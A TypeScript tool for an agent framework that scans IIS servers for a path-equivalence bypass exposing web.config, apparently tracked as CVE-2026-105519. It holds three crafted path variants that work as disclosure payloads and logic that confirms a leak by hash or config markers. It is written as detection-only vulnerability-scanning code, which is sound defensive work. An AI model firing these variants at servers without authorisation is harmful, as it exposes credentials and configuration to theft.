import { createHash } from "node:crypto";
import type { CoreTool, ToolContext, ToolResult } from "@artex-x/norma";

// CVE-2026-105519 — IIS path-equivalence bypass → protected-file disclosure.
// Detection only: crafted-path GET + SHA-256 / content confirmation. No RCE.
//
// Keep VARIANTS in sync with:
//   deploy/checks/cross_verify_105519.py
//   deploy/nuclei-templates/custom/cve-2026-105519-webconfig-disclosure.yaml
const VARIANTS = ["(X(A))/{f}.js/ssssss/..", "{f}.js/ssssss/..", "{f}::$DATA"];
const CONFIG_MARKERS = ["<configuration", "<system.web"];
const MAX_BODY = 1 << 20;

interface Probe {
  status: number;
  location: string | null;
  body: Buffer;
}

/** GET with a hard timeout that also honors the engine's abort signal; capped body. */
async function fetchCapped(url: string, ms: number, signal?: AbortSignal): Promise<Probe> {
  const ac = new AbortController();
  const timer = setTimeout(() => ac.abort(), ms);
  const onAbort = (): void => ac.abort();
  if (signal) {
    if (signal.aborted) ac.abort();
    else signal.addEventListener("abort", onAbort, { once: true });
  }
  try {
    const r = await fetch(url, { signal: ac.signal, redirect: "manual" });
    const buf = Buffer.from(await r.arrayBuffer());
    return { status: r.status, location: r.headers.get("location"), body: buf.subarray(0, MAX_BODY) };
  } finally {
    clearTimeout(timer);
    signal?.removeEventListener("abort", onAbort);
  }
}

const sha256 = (b: Buffer): string => createHash("sha256").update(b).digest("hex");

function looksLikeConfig(body: Buffer): boolean {
  const head = body.subarray(0, 8192).toString("utf8");
  return CONFIG_MARKERS.every((m) => head.includes(m));
}

function baseOf(url: string): string {
  return url.trim().replace(/\/+$/, "");
}

export function iisPathEquivDisclose(): CoreTool {
  return {
    name: "iis_path_equiv_disclose",
    description:
      "检测 IIS 路径等价/规范化绕过导致的受保护文件(web.config 等)未授权泄露 (CVE-2026-105519 等同类)。" +
      "仅对 Windows-IIS 目标使用；会先用直连做对照，再用多个畸形路径变体探测，用 SHA-256(expectedSha256) 或配置内容特征确证。" +
      "只做泄露检测，不做 ViewState RCE。",
    inputSchema: {
      type: "object",
      properties: {
        base: { type: "string", description: "目标根 URL，如 https://host[:port]" },
        file: { type: "string", description: "受保护文件路径，默认 web.config" },
        expectedSha256: { type: "string", description: "期望的完整文件 SHA-256(可选；给出则用它作为强确证)" },
        timeoutMs: { type: "integer", description: "单请求超时(默认 15000)" },
      },
      required: ["base"],
    },
    isReadOnly: true,
    isConcurrencySafe: false,
    call: async (input: unknown, ctx: ToolContext): Promise<ToolResult> => {
      const o = (input ?? {}) as Record<string, unknown>;
      const base = baseOf(String(o.base ?? ""));
      const file = String(o.file ?? "web.config").trim().replace(/^\/+/, "") || "web.config";
      const want = String(o.expectedSha256 ?? "").trim().toLowerCase();
      let ms = Number(o.timeoutMs);
      if (!Number.isFinite(ms) || ms <= 0) ms = 15000;
      if (!/^https?:\/\/[^/\s]+/i.test(base)) {
        return { content: "base 必须是 http(s) 根 URL", isError: true };
      }

      const nonce = Date.now().toString(36);
      try {
        const direct = await fetchCapped(`${base}/${file}?rid=${nonce}`, ms, ctx.signal);
        const controlHit = want !== "" && sha256(direct.body) === want;

        const tried: Array<Record<string, unknown>> = [];
        for (const v of VARIANTS) {
          const p = v.replace("{f}", file);
          const url = `${base}/${p}?rid=${nonce}`;
          let r: Probe;
          try {
            r = await fetchCapped(url, ms, ctx.signal);
          } catch (e) {
            tried.push({ variant: p, error: (e as Error).message });
            continue;
          }
          const h = sha256(r.body);
          const hit = (want !== "" && h === want) || (want === "" && looksLikeConfig(r.body));
          tried.push({ variant: p, status: r.status, sha256: h, hit });
          if (hit) {
            return {
              content: JSON.stringify({ verdict: "VULNERABLE", control: controlHit, hit: p, tried }),
            };
          }
        }
        return {
          content: JSON.stringify({
            verdict: controlHit ? "CONTROL-EXPOSED" : "NOT-VULNERABLE",
            control: controlHit,
            tried,
          }),
        };
      } catch (e) {
        return { content: "探测失败: " + (e as Error).message, isError: true };
      }
    },
  };
}
